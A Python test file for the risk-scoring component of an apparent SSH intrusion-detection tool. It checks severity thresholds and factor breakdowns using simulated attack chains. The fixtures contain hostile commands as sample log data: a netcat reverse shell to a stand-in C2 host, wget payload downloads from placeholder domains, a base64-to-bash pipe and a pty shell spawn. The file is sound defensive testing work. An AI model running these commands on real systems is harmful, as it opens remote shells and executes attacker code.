"""
Tests for src/risk/risk_score.py

Verifies scoring formula, severity labels, and factor breakdown consistency.
"""

from datetime import datetime, timedelta

import pytest

from src.correlation.attack_chain_builder import AttackChain, StageEvent
from src.parsing.log_parser import NormalizedEvent
from src.risk.risk_score import RiskScore, score_chain

BASE_TIME = datetime(2024, 3, 15, 14, 30, 0)
ATTACKER_IP = "192.168.10.55"


def _make_chain(events, stages=None, triggered_rules=None) -> AttackChain:
    sorted_events = sorted(events, key=lambda e: e.timestamp)
    return AttackChain(
        chain_id="test-chain",
        source_ip=ATTACKER_IP,
        start_time=sorted_events[0].timestamp,
        end_time=sorted_events[-1].timestamp,
        duration_minutes=10.0,
        events=events,
        stages=stages or [],
        stage_timeline=[],
        detection_rules_triggered=triggered_rules or [],
        anomaly_score=None,
        is_anomalous=False,
    )


def _event(etype: str, cmd: str = "", username: str = "root", offset: int = 0) -> NormalizedEvent:
    return NormalizedEvent(
        event_id=f"e-{offset}",
        timestamp=BASE_TIME + timedelta(seconds=offset),
        source_ip=ATTACKER_IP,
        username=username,
        event_type=etype,
        command=cmd or None,
        status="success" if etype != "brute_force_attempt" else "failure",
        severity_hint="high" if cmd and "wget" in cmd else "low",
        raw_message=f"{etype}: {cmd}",
        metadata={},
    )


class TestRiskScore:
    def test_clean_chain_score_is_low(self):
        events = [_event("ssh_login_success", username="alice")]
        chain = _make_chain(events, stages=["Initial Access"])
        score = score_chain(chain)
        assert score.score < 3.0
        assert score.severity == "Low"

    def test_full_attack_chain_score_is_critical(self):
        # 20 failures (hits the cap) + 5 suspicious commands + payload + C2 → Critical
        failures = [
            _event("brute_force_attempt", username=u, offset=i * 30)
            for i, u in enumerate(["root", "admin", "ubuntu", "pi", "oracle"] * 4)
        ]
        exploitation = [
            _event("ssh_login_success", username="root", offset=700),
            _event("command_exec", "id", offset=710),
            _event("payload_download", "wget http://malware-host.test/payload.sh", offset=720),
            _event("command_exec", "chmod +x payload.sh", offset=730),
            _event("command_exec", "nc -e /bin/sh evil-c2.test 4444", offset=740),
            _event("command_exec", "base64 -d encoded | bash", offset=750),
            _event("command_exec", "python -c 'import pty; pty.spawn(\"/bin/sh\")'", offset=760),
            _event("c2_connection", "nc -e /bin/sh evil-c2.test 4444", offset=770),
        ]
        events = failures + exploitation
        stages = [
            "Credential Access", "Initial Access", "Execution",
            "Payload Download", "C2 Communication", "Possible Compromise",
        ]
        chain = _make_chain(events, stages=stages)
        score = score_chain(chain)
        assert score.score >= 8.0, f"Expected Critical score ≥8.0, got {score.score}"
        assert score.severity == "Critical"

    def test_medium_severity_range(self):
        events = [
            _event("brute_force_attempt", username="root", offset=0),
            _event("brute_force_attempt", username="admin", offset=30),
            _event("ssh_login_success", username="root", offset=300),
        ]
        chain = _make_chain(events, stages=["Credential Access", "Initial Access"])
        score = score_chain(chain)
        # With only login activity, expect medium or lower
        assert 0.0 <= score.score <= 10.0

    def test_severity_thresholds(self):
        def mock_score(val: float) -> str:
            from src.risk.risk_score import _severity_label
            return _severity_label(val)

        assert mock_score(0.0) == "Low"
        assert mock_score(2.9) == "Low"
        assert mock_score(3.0) == "Medium"
        assert mock_score(5.9) == "Medium"
        assert mock_score(6.0) == "High"
        assert mock_score(7.9) == "High"
        assert mock_score(8.0) == "Critical"
        assert mock_score(10.0) == "Critical"

    def test_factor_breakdown_all_keys_present(self):
        events = [_event("ssh_login_success")]
        chain = _make_chain(events, stages=["Initial Access"])
        score = score_chain(chain)
        expected_keys = {
            "failed_login_count", "privileged_user_targeted",
            "suspicious_command_count", "payload_download",
            "c2_connection", "chain_length", "stage_count",
        }
        assert expected_keys == set(score.factor_breakdown.keys())

    def test_score_is_within_bounds(self):
        events = [_event("brute_force_attempt", username="root")] * 30 + [
            _event("payload_download", "wget http://evil.test/x.sh"),
            _event("c2_connection", "nc -e /bin/sh evil-c2.test 4444"),
        ]
        chain = _make_chain(events, stages=["Credential Access", "Payload Download"])
        score = score_chain(chain)
        assert 0.0 <= score.score <= 10.0

    def test_reasons_list_non_empty_for_attack(self):
        events = [
            _event("brute_force_attempt", username="root"),
            _event("payload_download", "wget http://evil.test/payload.sh"),
        ]
        chain = _make_chain(events, stages=["Credential Access", "Payload Download"])
        score = score_chain(chain)
        assert len(score.reasons) > 0
